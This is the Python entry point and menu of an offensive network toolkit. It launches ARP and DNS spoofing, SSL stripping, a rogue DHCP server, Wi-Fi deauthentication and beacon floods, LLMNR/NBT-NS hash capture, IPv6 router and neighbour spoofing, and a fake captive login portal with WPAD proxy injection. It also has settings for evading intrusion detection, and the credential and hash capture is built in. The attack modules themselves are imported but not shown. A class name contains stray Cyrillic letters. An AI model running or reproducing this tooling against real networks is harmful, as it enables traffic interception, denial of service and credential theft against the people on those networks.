#!/usr/bin/env python3
"""
Spoof Toolkit v2.1 — Entry point.
Animated banner, preflight check, interactive menu.
Usage: sudo python3 spoof_toolkit.py [--preflight] [--prism] [--version]
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys
from pathlib import Path
from typing import Optional

# ── Bootstrap: make imports work from the project root ──────────────────────
PROJECT_ROOT = Path(__file__).parent
sys.path.insert(0, str(PROJECT_ROOT))

from rich.console import Console
from rich.panel import Panel

from core.session import new_session, Session
from core.banner import show_banner
from core.menu import Menu, PromptHelper
from core.preflight import run_preflight

console = Console()


# ── i18n loader ─────────────────────────────────────────────────────────────

_STRINGS: dict = {}

def _load_language(lang: str) -> dict:
    """Load UI strings from i18n/{lang}.json, falling back to English."""
    path = PROJECT_ROOT / "i18n" / f"{lang}.json"
    if not path.exists():
        path = PROJECT_ROOT / "i18n" / "en.json"
    if path.exists():
        return json.loads(path.read_text(encoding="utf-8"))
    return {}

def _detect_language() -> str:
    """Auto-detect language from LANG environment variable."""
    lang_env = os.environ.get("LANG", "").lower()
    if lang_env.startswith("hi"):
        return "hi"
    elif lang_env.startswith("ar"):
        return "ar"
    elif lang_env.startswith("zh"):
        return "zh"
    elif lang_env.startswith("fr"):
        return "fr"
    elif lang_env.startswith("es"):
        return "es"
    return "en"

def t(key: str, default: str = "") -> str:
    """Translate a UI string key."""
    return _STRINGS.get(key, default or key)


# ── Submenu helpers ──────────────────────────────────────────────────────────

def _configure_session_basics(session: Session) -> bool:
    """Prompt for interface, target, and gateway. Returns False if user cancels."""
    p = PromptHelper
    console.print("\n  [cyan]Configure attack parameters[/cyan]")

    iface = p.iface("Interface", session.iface or "eth0")
    if not iface:
        return False

    target = p.ip("Target IP", session.target_ip)
    if not target:
        console.print("  [red]Target IP is required.[/red]")
        return False

    gateway = p.ip("Gateway IP", session.gateway_ip)

    session.iface      = iface
    session.target_ip  = target
    session.gateway_ip = gateway

    # Auto-resolve MACs if not already set
    if not session.target_mac and session.target_ip:
        _resolve_session_macs(session)

    return True


def _resolve_session_macs(session: Session) -> None:
    """Blocking MAC resolution for the pre-attack setup flow."""
    try:
        from attacks.arp_spoof import resolve_mac, get_attacker_mac, get_attacker_ip

        if session.target_ip and not session.target_mac:
            console.print(f"  [*] Resolving {session.target_ip}...", end="")
            mac = resolve_mac(session.target_ip, session.iface)
            if mac:
                session.target_mac = mac
                console.print(f" [green]{mac}[/green]")
            else:
                console.print(" [red]timeout[/red]")

        if session.gateway_ip and not session.gateway_mac:
            console.print(f"  [*] Resolving {session.gateway_ip}...", end="")
            mac = resolve_mac(session.gateway_ip, session.iface)
            if mac:
                session.gateway_mac = mac
                console.print(f" [green]{mac}[/green]")
            else:
                console.print(" [red]timeout[/red]")

        session.attacker_mac = get_attacker_mac(session.iface)
        session.attacker_ip  = get_attacker_ip(session.iface)
    except Exception as e:
        console.print(f"  [yellow]MAC resolution error: {e}[/yellow]")


# ── ARP Spoofing Submenu ─────────────────────────────────────────────────────

def arp_submenu(session: Session) -> None:
    """ARP spoofing submenu."""
    menu = Menu("ARP Spoofing", breadcrumbs=["Main"])
    menu.add("1", "MitM          — intercept all bidirectional traffic", lambda: _run_arp(session, "mitm"))
    menu.add("2", "DoS           — kill victim connectivity",             lambda: _run_arp(session, "dos"))
    menu.add("3", "One-way       — capture outbound only",                lambda: _run_arp(session, "oneway"))
    menu.add("4", "Gateway-only  — intercept inbound to victim",          lambda: _run_arp(session, "gateway_only"))
    menu.add("5", "Network scan  — discover live hosts (ARP scan)",       lambda: _run_scan(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_arp(session: Session, mode: str) -> None:
    """Configure and launch ARP spoofing."""
    session.arp_mode = mode
    if not _configure_session_basics(session):
        return

    duration = PromptHelper.integer("Duration seconds (0=infinite)", 0)
    session.duration = duration if duration > 0 else None
    session.mac_randomize = PromptHelper.confirm("Randomize source MAC?")

    from attacks.arp_spoof import ARPSpoofer
    spoofer = ARPSpoofer(session)
    try:
        asyncio.run(spoofer.start())
    except KeyboardInterrupt:
        pass


def _run_scan(session: Session) -> None:
    """Run an ARP network scan."""
    iface = PromptHelper.iface("Interface", session.iface or "eth0")
    cidr  = PromptHelper.text("CIDR range", "192.168.1.0/24")
    console.print(f"  [*] Scanning {cidr} on {iface}...")

    from attacks.arp_spoof import scan_network
    hosts = scan_network(cidr, iface)
    if hosts:
        console.print(f"  [green]Found {len(hosts)} host(s):[/green]")
        for h in hosts:
            console.print(f"    {h['ip']:16s}  {h['mac']}")
    else:
        console.print("  [yellow]No hosts found.[/yellow]")
    input("\n  Press Enter to continue...")


# ── DNS Spoofing Submenu ─────────────────────────────────────────────────────

def dns_submenu(session: Session) -> None:
    """DNS spoofing submenu."""
    menu = Menu("DNS Spoofing", breadcrumbs=["Main"])
    menu.add("1", "Selective     — spoof specific domains",         lambda: _run_dns(session, "selective"))
    menu.add("2", "Spoof all     — redirect every DNS query",       lambda: _run_dns(session, "spoof_all"))
    menu.add("3", "Rules file    — load from rules/spoof_rules.txt",lambda: _run_dns(session, "rules_file"))
    menu.add("4", "NXDOMAIN      — inject DNS DoS for domains",     lambda: _run_dns(session, "nxdomain"))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_dns(session: Session, mode: str) -> None:
    """Configure and launch DNS spoofing."""
    session.dns_mode = mode
    session.spoof_all = (mode == "spoof_all")

    iface = PromptHelper.iface("Interface", session.iface or "eth0")
    session.iface = iface

    if mode in ("selective", "nxdomain"):
        domains_str = PromptHelper.text("Domains (comma-separated)", "google.com")
        session.spoof_domains = [d.strip() for d in domains_str.split(",") if d.strip()]

    if mode != "rules_file":
        fake_ip = PromptHelper.ip("Fake IP (redirect to)", session.fake_ip or "10.0.0.100")
        session.fake_ip = fake_ip

    target = PromptHelper.ip("Target IP (blank=all hosts)", session.target_ip)
    session.target_ip = target

    from attacks.dns_spoof import DNSSpoofer
    spoofer = DNSSpoofer(session)
    try:
        asyncio.run(spoofer.start())
    except KeyboardInterrupt:
        pass


# ── Combined MitM Submenu ────────────────────────────────────────────────────

def mitm_submenu(session: Session) -> None:
    """Combined MitM submenu."""
    menu = Menu("Combined MitM", breadcrumbs=["Main"])
    menu.add("1", "Full attack   — ARP + DNS + credential capture", lambda: _run_mitm(session))
    menu.add("2", "Timed attack  — run for N seconds then restore", lambda: _run_mitm_timed(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_mitm(session: Session, duration: Optional[int] = None) -> None:
    """Configure and launch combined MitM."""
    if not _configure_session_basics(session):
        return

    fake_ip = PromptHelper.ip("Fake IP (DNS redirect)", session.fake_ip or "10.0.0.100")
    session.fake_ip = fake_ip

    domains_str = PromptHelper.text("Domains to spoof (blank=spoof all)", "")
    if domains_str:
        session.spoof_domains = [d.strip() for d in domains_str.split(",") if d.strip()]
        session.spoof_all = False
    else:
        session.spoof_all = True
        session.dns_mode  = "spoof_all"

    if duration is not None:
        session.duration = duration

    from attacks.combined_mitm import CombinedMitM
    mitm = CombinedMitM(session)
    try:
        asyncio.run(mitm.run())
    except KeyboardInterrupt:
        pass


def _run_mitm_timed(session: Session) -> None:
    duration = PromptHelper.integer("Duration (seconds)", 60)
    _run_mitm(session, duration=duration)


# ── SSL Strip Submenu ────────────────────────────────────────────────────────

def ssl_submenu(session: Session) -> None:
    """SSL strip submenu."""
    menu = Menu("SSL Strip", breadcrumbs=["Main"])
    menu.add("1", "Start SSL strip proxy (Linux only)", lambda: _run_ssl(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_ssl(session: Session) -> None:
    iface  = PromptHelper.iface("Interface", session.iface or "eth0")
    target = PromptHelper.ip("Target IP (blank=all)", session.target_ip)
    session.iface     = iface
    session.target_ip = target

    from attacks.ssl_strip import SSLStrip
    strip = SSLStrip(session)
    try:
        asyncio.run(strip.start())
    except KeyboardInterrupt:
        pass


# ── Rogue DHCP Submenu ───────────────────────────────────────────────────────

def dhcp_submenu(session: Session) -> None:
    """Rogue DHCP submenu."""
    menu = Menu("Rogue DHCP", breadcrumbs=["Main"])
    menu.add("1", "Start rogue DHCP server", lambda: _run_dhcp(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_dhcp(session: Session) -> None:
    iface      = PromptHelper.iface("Interface", session.iface or "eth0")
    attacker_ip = PromptHelper.ip("Attacker IP (offered as gateway)", session.attacker_ip or "192.168.1.200")
    session.iface       = iface
    session.attacker_ip = attacker_ip

    from attacks.arp_spoof import get_attacker_mac
    session.attacker_mac = get_attacker_mac(iface)

    from attacks.rogue_dhcp import RogueDHCP
    dhcp = RogueDHCP(session)
    try:
        asyncio.run(dhcp.start())
    except KeyboardInterrupt:
        dhcp.print_lease_table()


# ── Wireless Adapter Submenu ─────────────────────────────────────────────────

def wireless_submenu(session: Session) -> None:
    """Wireless adapter management submenu."""
    wm = session.wireless_manager
    menu = Menu("Wireless Adapter", breadcrumbs=["Main"])
    menu.add("1", "Detect adapters",              lambda: _detect_adapters(session))
    menu.add("2", "Enable monitor mode",          lambda: _enable_monitor(session))
    menu.add("3", "Disable monitor mode",         lambda: _disable_monitor(session))
    menu.add("4", "Channel hop",                  lambda: _channel_hop(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _detect_adapters(session: Session) -> None:
    from wireless.adapter import WirelessManager
    wm = WirelessManager()
    session.wireless_manager = wm
    wm.auto_detect()
    wm.report()
    if wm.adapters:
        best = wm.get_best_interface()
        if PromptHelper.confirm(f"Use {best} as interface?"):
            session.iface = best
    input("\n  Press Enter to continue...")


def _enable_monitor(session: Session) -> None:
    iface = PromptHelper.iface("Interface to put in monitor mode", session.iface)
    wm = session.wireless_manager
    if wm is None:
        from wireless.adapter import WirelessManager
        wm = WirelessManager()
        session.wireless_manager = wm
    mon = wm.enable_monitor(iface)
    if mon:
        session.monitor_iface = mon
        session.iface = mon
    input("\n  Press Enter to continue...")


def _disable_monitor(session: Session) -> None:
    if session.monitor_iface:
        wm = session.wireless_manager
        if wm:
            wm.disable_monitor(session.monitor_iface)
        session.monitor_iface = None
    else:
        console.print("  [yellow]No monitor interface set in session.[/yellow]")
    input("\n  Press Enter to continue...")


def _channel_hop(session: Session) -> None:
    iface    = PromptHelper.iface("Monitor interface", session.monitor_iface or session.iface)
    interval = float(PromptHelper.text("Hop interval (seconds)", "0.5"))
    channels_str = PromptHelper.text("Channels (comma-separated, blank=1-14)", "")
    channels = ([int(c.strip()) for c in channels_str.split(",") if c.strip()]
                or list(range(1, 15)))

    from wireless.adapter import WirelessManager
    wm = WirelessManager()
    try:
        asyncio.run(wm.channel_hop(iface, channels, interval))
    except KeyboardInterrupt:
        pass


# ── 802.11 Wireless Attacks Submenu ─────────────────────────────────────────

def wireless_attacks_submenu(session: Session) -> None:
    """802.11 Deauth + Beacon Flood + AP Scanner."""
    menu = Menu("802.11 Wireless Attacks", breadcrumbs=["Main"])
    menu.add("1", "Deauth          — kick client(s) off an AP",           lambda: _run_deauth(session))
    menu.add("2", "Beacon Flood    — flood airwaves with fake SSIDs",      lambda: _run_beacon_flood(session))
    menu.add("3", "AP Scanner      — passive beacon scan for APs",         lambda: _run_ap_scan(session))
    menu.add("4", "Client Scanner  — find clients on a specific AP",       lambda: _run_client_scan(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_deauth(session: Session) -> None:
    """Configure and launch 802.11 deauth attack."""
    from attacks.deauth import Deauth80211, BROADCAST_MAC
    d = Deauth80211(session)

    iface = PromptHelper.iface("Monitor interface", session.monitor_iface or session.iface)
    session.monitor_iface = iface
    session.iface = iface

    d.bssid = PromptHelper.text("Target AP BSSID (e.g. aa:bb:cc:dd:ee:ff)", "")
    if not d.bssid:
        console.print("  [red]BSSID is required[/red]")
        return

    d.channel = PromptHelper.integer("AP Channel", 6)
    target = PromptHelper.text("Target client MAC (blank=broadcast all)", "")
    d.target_mac = target.strip() or BROADCAST_MAC
    d.count = PromptHelper.integer("Number of bursts (0=∞)", 0)
    d.interval = float(PromptHelper.text("Interval between bursts (sec)", "0.1"))

    try:
        asyncio.run(d.start())
    except KeyboardInterrupt:
        pass


def _run_beacon_flood(session: Session) -> None:
    """Configure and launch beacon flood."""
    from attacks.beacon_flood import BeaconFlood
    bf = BeaconFlood(session)

    iface = PromptHelper.iface("Monitor interface", session.monitor_iface or session.iface)
    session.monitor_iface = iface
    session.iface = iface

    mode = PromptHelper.choice("SSID mode", ["random", "funny", "sequential", "wordlist", "list"])
    bf.ssid_mode = mode
    bf.channel = PromptHelper.integer("Channel to flood", 6)
    bf.randomize_bssid = PromptHelper.confirm("Randomize BSSID per frame?")

    if mode == "wordlist":
        bf.wordlist_path = PromptHelper.text("Wordlist file path", "wordlists/domains.txt")
    elif mode == "list":
        raw = PromptHelper.text("SSIDs (comma-separated)", "FreeWifi,OpenAP,Hotspot")
        bf.ssid_list = [s.strip() for s in raw.split(",") if s.strip()]

    rate_str = PromptHelper.text("Beacons per second (~100 default)", "100")
    try:
        bf.interval = 1.0 / max(1, int(rate_str))
    except ValueError:
        bf.interval = 0.01

    try:
        asyncio.run(bf.start())
    except KeyboardInterrupt:
        pass


def _run_ap_scan(session: Session) -> None:
    """Passive AP beacon scan."""
    from attacks.deauth import APScanner
    iface = PromptHelper.iface("Monitor interface", session.monitor_iface or session.iface)
    duration = float(PromptHelper.text("Scan duration (seconds)", "15"))
    scanner = APScanner(iface, duration)
    try:
        asyncio.run(scanner.scan())
        scanner.print_results()
    except KeyboardInterrupt:
        scanner.print_results()
    input("\n  Press Enter to continue...")


def _run_client_scan(session: Session) -> None:
    """Scan for clients on a specific BSSID."""
    from attacks.deauth import scan_clients
    iface = PromptHelper.iface("Monitor interface", session.monitor_iface or session.iface)
    bssid = PromptHelper.text("AP BSSID", "")
    if not bssid:
        console.print("  [red]BSSID required[/red]")
        return
    duration = float(PromptHelper.text("Scan duration (seconds)", "10"))
    console.print(f"  [*] Scanning for clients on {bssid}...")
    clients = scan_clients(iface, bssid, duration)
    if clients:
        console.print(f"  [green]Found {len(clients)} client(s):[/green]")
        for c in clients:
            console.print(f"    {c}")
    else:
        console.print("  [yellow]No clients detected.[/yellow]")
    input("\n  Press Enter to continue...")


# ── LLMNR / NBT-NS Submenu ───────────────────────────────────────────────────

def llmnr_submenu(session: Session) -> None:
    """LLMNR / NBT-NS / mDNS poisoning submenu."""
    menu = Menu("LLMNR / NBT-NS Poisoner", breadcrumbs=["Main"])
    menu.add("1", "Start poisoner  — LLMNR + NBT-NS + mDNS", lambda: _run_llmnr(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_llmnr(session: Session) -> None:
    from attacks.llmnr_nbt import LLMNRPoisoner

    iface = PromptHelper.iface("Interface", session.iface or "eth0")
    session.iface = iface

    if not session.attacker_ip:
        from attacks.arp_spoof import get_attacker_ip, get_attacker_mac
        session.attacker_ip  = get_attacker_ip(iface)
        session.attacker_mac = get_attacker_mac(iface)

    p = LLMNRPoisoner(session)
    poison_all = PromptHelper.confirm("Poison ALL hostname queries?")
    p._poison_all = poison_all
    if not poison_all:
        raw = PromptHelper.text("Target hostnames (comma-separated)", "fileserver,nas,share")
        p._targets = [h.strip() for h in raw.split(",") if h.strip()]

    try:
        asyncio.run(p.start())
    except KeyboardInterrupt:
        pass

    # Offer to export captured hashes
    if p.captured_hashes and PromptHelper.confirm("Export captured hashes to file?"):
        path = PromptHelper.text("Output path", "output/hashes.txt")
        p.export_hashes(path)


# ── IPv6 Attacks Submenu ─────────────────────────────────────────────────────

def ipv6_submenu(session: Session) -> None:
    """IPv6 attack submenu (RA + NDP spoofing)."""
    menu = Menu("IPv6 Attacks", breadcrumbs=["Main"])
    menu.add("1", "RA Spoof  — ICMPv6 Router Advertisement (gateway hijack)", lambda: _run_ra_spoof(session))
    menu.add("2", "NDP Spoof — Neighbor Advertisement poison (IPv6 ARP)",      lambda: _run_ndp_spoof(session))
    menu.add("3", "Full IPv6 MitM — RA + NDP + forwarding",                    lambda: _run_ipv6_mitm(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_ra_spoof(session: Session) -> None:
    from attacks.icmpv6_ra import ICMPv6RASpoofер

    ra = ICMPv6RASpoofер(session)
    ra.attacker_ipv6 = PromptHelper.text("Attacker IPv6 (link-local)", "fe80::1")
    ra.prefix = PromptHelper.text("Prefix to advertise", "fd00::/64")
    ra.dns_ipv6 = PromptHelper.text("Rogue DNS IPv6 (blank=attacker)", "")
    ra.mode = PromptHelper.choice("Mode", ["periodic", "responsive", "flood"])
    if ra.mode == "periodic":
        ra.interval = float(PromptHelper.text("RA interval (seconds)", "30"))

    try:
        asyncio.run(ra.start())
    except KeyboardInterrupt:
        pass


def _run_ndp_spoof(session: Session) -> None:
    from attacks.ndp_spoof import NDPSpoofer

    n = NDPSpoofer(session)
    n.target_ipv6  = PromptHelper.text("Target IPv6 address", "")
    n.gateway_ipv6 = PromptHelper.text("Gateway IPv6 address", "fe80::1")
    n.mode = PromptHelper.choice("Mode", ["mitm", "dos", "oneway", "responsive"])

    try:
        asyncio.run(n.start())
    except KeyboardInterrupt:
        pass


def _run_ipv6_mitm(session: Session) -> None:
    """Launch RA + NDP concurrently for full IPv6 MitM."""
    from attacks.icmpv6_ra import ICMPv6RASpoofер
    from attacks.ndp_spoof import NDPSpoofer

    iface = PromptHelper.iface("Interface", session.iface or "eth0")
    session.iface = iface

    ra = ICMPv6RASpoofер(session)
    ra.attacker_ipv6 = PromptHelper.text("Attacker link-local IPv6", "fe80::1")
    ra.prefix = PromptHelper.text("Prefix to advertise", "fd00::/64")
    ra.mode = "responsive"

    ndp = NDPSpoofer(session)
    ndp.target_ipv6  = PromptHelper.text("Target IPv6", "")
    ndp.gateway_ipv6 = PromptHelper.text("Gateway IPv6", "fe80::1")
    ndp.attacker_ipv6 = ra.attacker_ipv6
    ndp.mode = "mitm"

    async def _ipv6_mitm_runner():
        await asyncio.gather(ra.start(), ndp.start())

    try:
        asyncio.run(_ipv6_mitm_runner())
    except KeyboardInterrupt:
        pass


# ── Captive Portal Submenu ───────────────────────────────────────────────────

def portal_submenu(session: Session) -> None:
    """Captive portal submenu."""
    menu = Menu("Captive Portal", breadcrumbs=["Main"])
    menu.add("1", "Start portal     — serve fake login page",           lambda: _run_portal(session))
    menu.add("2", "WPAD injection   — browser proxy auto-config",       lambda: _run_wpad(session))
    menu.add("3", "Portal + WPAD    — combined credential capture",     lambda: _run_portal_wpad(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _run_portal(session: Session) -> None:
    from attacks.captive_portal import CaptivePortal
    cp = CaptivePortal(session)
    cp.template = PromptHelper.choice("Portal template", ["hotel", "corporate", "cafe", "isp"])
    cp.port = PromptHelper.integer("Listen port", 8080)
    try:
        asyncio.run(cp.start())
    except KeyboardInterrupt:
        cp.print_captures()


def _run_wpad(session: Session) -> None:
    from attacks.wpad import WPADServer
    w = WPADServer(session)

    if not session.attacker_ip:
        from attacks.arp_spoof import get_attacker_ip
        session.attacker_ip = get_attacker_ip(session.iface or "eth0")

    w.proxy_host = session.attacker_ip
    w.proxy_port = PromptHelper.integer("Proxy port (traffic interceptor)", 8080)
    w.port = PromptHelper.integer("WPAD HTTP listen port", 80)
    inject = PromptHelper.confirm("Inject WPAD DNS rules into session?")
    if inject:
        w.inject_dns_rules()

    try:
        asyncio.run(w.start())
    except KeyboardInterrupt:
        pass


def _run_portal_wpad(session: Session) -> None:
    """Run captive portal + WPAD server together."""
    from attacks.captive_portal import CaptivePortal
    from attacks.wpad import WPADServer

    iface = PromptHelper.iface("Interface", session.iface or "eth0")
    session.iface = iface
    if not session.attacker_ip:
        from attacks.arp_spoof import get_attacker_ip, get_attacker_mac
        session.attacker_ip  = get_attacker_ip(iface)
        session.attacker_mac = get_attacker_mac(iface)

    cp = CaptivePortal(session)
    cp.template = PromptHelper.choice("Portal template", ["hotel", "corporate", "cafe", "isp"])
    cp.port = 8080

    w = WPADServer(session)
    w.proxy_host = session.attacker_ip
    w.proxy_port = 8080
    w.port = 80
    w.inject_dns_rules()

    async def _combined():
        await asyncio.gather(cp.start(), w.start())

    try:
        asyncio.run(_combined())
    except KeyboardInterrupt:
        cp.print_captures()


# ── Evasion / Jitter Config ──────────────────────────────────────────────────

def evasion_submenu(session: Session) -> None:
    """Evasion and timing configuration."""
    menu = Menu("Evasion Settings", breadcrumbs=["Main"])
    menu.add("1", f"Timing jitter   — current: ±{session.timing_jitter:.2f}s",
             lambda: _set_jitter(session))
    menu.add("2", f"MAC randomize   — current: {session.mac_randomize}",
             lambda: _toggle_mac_rand(session))
    menu.add("─", "", lambda: None)
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _set_jitter(session: Session) -> None:
    jitter = float(PromptHelper.text("Timing jitter in seconds (0=off, 0.5=±0.5s)", "0.0"))
    session.timing_jitter = max(0.0, jitter)
    console.print(f"  [green]✓ Timing jitter set to ±{session.timing_jitter:.2f}s[/green]")


def _toggle_mac_rand(session: Session) -> None:
    session.mac_randomize = not session.mac_randomize
    console.print(f"  [green]✓ MAC randomization: {session.mac_randomize}[/green]")


# ── PRISM Dashboard ──────────────────────────────────────────────────────────

def launch_prism(session: Session) -> None:
    """Launch the PRISM live dashboard."""
    from dashboard.prism import run_dashboard_standalone
    try:
        asyncio.run(run_dashboard_standalone(session))
    except KeyboardInterrupt:
        pass


# ── Report Generation ────────────────────────────────────────────────────────

def generate_report(session: Session) -> None:
    """Generate JSON, Markdown, and HTML session reports."""
    from core.reporter import Reporter
    from core.logger import HMACChainedLogger

    console.print("\n  [*] Generating session report...")
    logger = HMACChainedLogger(session.session_id)
    reporter = Reporter(session, logger)
    json_p, md_p, html_p = reporter.generate_all()
    console.print(f"\n  [green]✓ Reports saved:[/green]")
    console.print(f"      JSON:     {json_p}")
    console.print(f"      Markdown: {md_p}")
    console.print(f"      HTML:     {html_p}")
    input("\n  Press Enter to continue...")


# ── Language Switcher ────────────────────────────────────────────────────────

def language_submenu(session: Session) -> None:
    """Language selection submenu."""
    langs = [
        ("1", "English",  "en"),
        ("2", "हिन्दी (Hindi)", "hi"),
        ("3", "العربية (Arabic)", "ar"),
        ("4", "中文 (Chinese)", "zh"),
        ("5", "Français (French)", "fr"),
        ("6", "Español (Spanish)", "es"),
    ]
    menu = Menu("Language", breadcrumbs=["Main"])
    for key, label, code in langs:
        menu.add(key, label, lambda c=code: _switch_language(session, c))
    menu.add("0", "Back to main menu", menu.stop)
    menu.run()


def _switch_language(session: Session, lang: str) -> None:
    global _STRINGS
    session.language = lang
    _STRINGS = _load_language(lang)
    console.print(f"  [green]Language set to: {lang}[/green]")


# ── Main Menu ────────────────────────────────────────────────────────────────

def main_menu(session: Session) -> None:
    """Build and run the main interactive menu."""
    show_banner(session)

    menu = Menu(
        t("menu_title", "SPOOF TOOLKIT v2.1 — INTERACTIVE MENU"),
        subtitle="Authorized security testing only",
    )
    # ── Layer 2 / 3 (Ethernet + IP) ──────────────────────────────────────
    menu.add("1", t("menu_arp",    "ARP Spoofing       — cache poison, MitM, DoS, one-way"),    lambda: arp_submenu(session))
    menu.add("2", t("menu_dns",    "DNS Spoofing       — domain hijack, spoof-all, NXDOMAIN"),   lambda: dns_submenu(session))
    menu.add("3", t("menu_mitm",   "Combined MitM      — ARP + DNS + credential capture chain"), lambda: mitm_submenu(session))
    menu.add("4", t("menu_ssl",    "SSL Strip          — HTTPS downgrade interception"),          lambda: ssl_submenu(session))
    menu.add("5", t("menu_dhcp",   "Rogue DHCP         — gateway hijack via fake DHCP server"),  lambda: dhcp_submenu(session))
    # ── 802.11 Wireless ───────────────────────────────────────────────────
    menu.add("─", "", lambda: None)
    menu.add("6", "802.11 Wireless  — deauth, beacon flood, AP/client scan",  lambda: wireless_attacks_submenu(session))
    menu.add("7", "LLMNR / NBT-NS   — Responder-style hash capture",          lambda: llmnr_submenu(session))
    menu.add("8", "IPv6 Attacks     — RA spoof + NDP poison (IPv6 MitM)",     lambda: ipv6_submenu(session))
    menu.add("9", "Captive Portal   — fake login page + WPAD proxy inject",   lambda: portal_submenu(session))
    # ── Infrastructure ────────────────────────────────────────────────────
    menu.add("─", "", lambda: None)
    menu.add("A", t("menu_wireless", "Wireless Adapter   — detect, monitor mode, channel hop"),   lambda: wireless_submenu(session))
    menu.add("E", "Evasion          — timing jitter, MAC rotate, IDS evasion",lambda: evasion_submenu(session))
    menu.add("P", t("menu_prism",    "PRISM Dashboard    — live 3-panel TUI attack monitor"),      lambda: launch_prism(session))
    menu.add("R", t("menu_report",   "Session Report     — generate JSON / Markdown / HTML"),      lambda: generate_report(session))
    menu.add("F", t("menu_preflight","Preflight Check    — verify all dependencies and privileges"),lambda: run_preflight())
    menu.add("L", t("menu_language", "Language           — switch UI language"),                   lambda: language_submenu(session))
    menu.add("─", "", lambda: None)
    menu.add("0", t("menu_exit",     "Exit"), lambda: _exit(session))
    menu.run()


def _exit(session: Session) -> None:
    """Clean exit — offer to generate a report if there's session data."""
    if session.attacks_run:
        if PromptHelper.confirm("\n  Generate session report before exiting?"):
            generate_report(session)
    console.print("\n  [cyan]Spoof Toolkit — session ended[/cyan]")
    console.print(f"  Session ID: {session.session_id}")
    console.print(f"  Duration:   {session.duration_seconds:.0f}s")
    console.print(f"  Attacks:    {', '.join(session.attacks_run) or 'none'}")
    console.print(f"  Creds:      {len(session.captured_creds)}")
    console.print()
    sys.exit(0)


# ── CLI Entry Point ──────────────────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    """Parse command-line arguments."""
    parser = argparse.ArgumentParser(
        prog="spoof-toolkit",
        description="Spoof Toolkit v2.0 — authorized security testing only",
    )
    parser.add_argument("--preflight", action="store_true",
                        help="Run dependency/privilege checks and exit")
    parser.add_argument("--prism", action="store_true",
                        help="Launch PRISM dashboard directly")
    parser.add_argument("--version", action="store_true",
                        help="Show version and exit")
    parser.add_argument("--lang", default="",
                        help="Force UI language (en, hi, ar, zh, fr, es)")
    return parser.parse_args()


def main() -> None:
    """Main entry point."""
    global _STRINGS

    args = parse_args()

    if args.version:
        print("Spoof Toolkit v2.1 — by amibhai | authorized testing only")
        sys.exit(0)

    # Bootstrap session
    session = new_session()

    # Language detection
    lang = args.lang or _detect_language()
    session.language = lang
    _STRINGS = _load_language(lang)

    # Wireless detection at startup
    try:
        from wireless.adapter import WirelessManager
        wm = WirelessManager()
        wm.auto_detect()
        session.wireless_manager = wm
        if wm.adapters:
            for a in wm.adapters:
                if a.is_monitor():
                    session.monitor_iface = a.name
                    session.iface = a.name
                    break
    except Exception:
        pass

    if args.preflight:
        run_preflight()
        sys.exit(0)

    if args.prism:
        show_banner(session, animate=False)
        launch_prism(session)
        sys.exit(0)

    # Interactive menu
    try:
        main_menu(session)
    except KeyboardInterrupt:
        console.print("\n\n  [yellow]Interrupted — exiting[/yellow]")
        sys.exit(0)


if __name__ == "__main__":
    main()
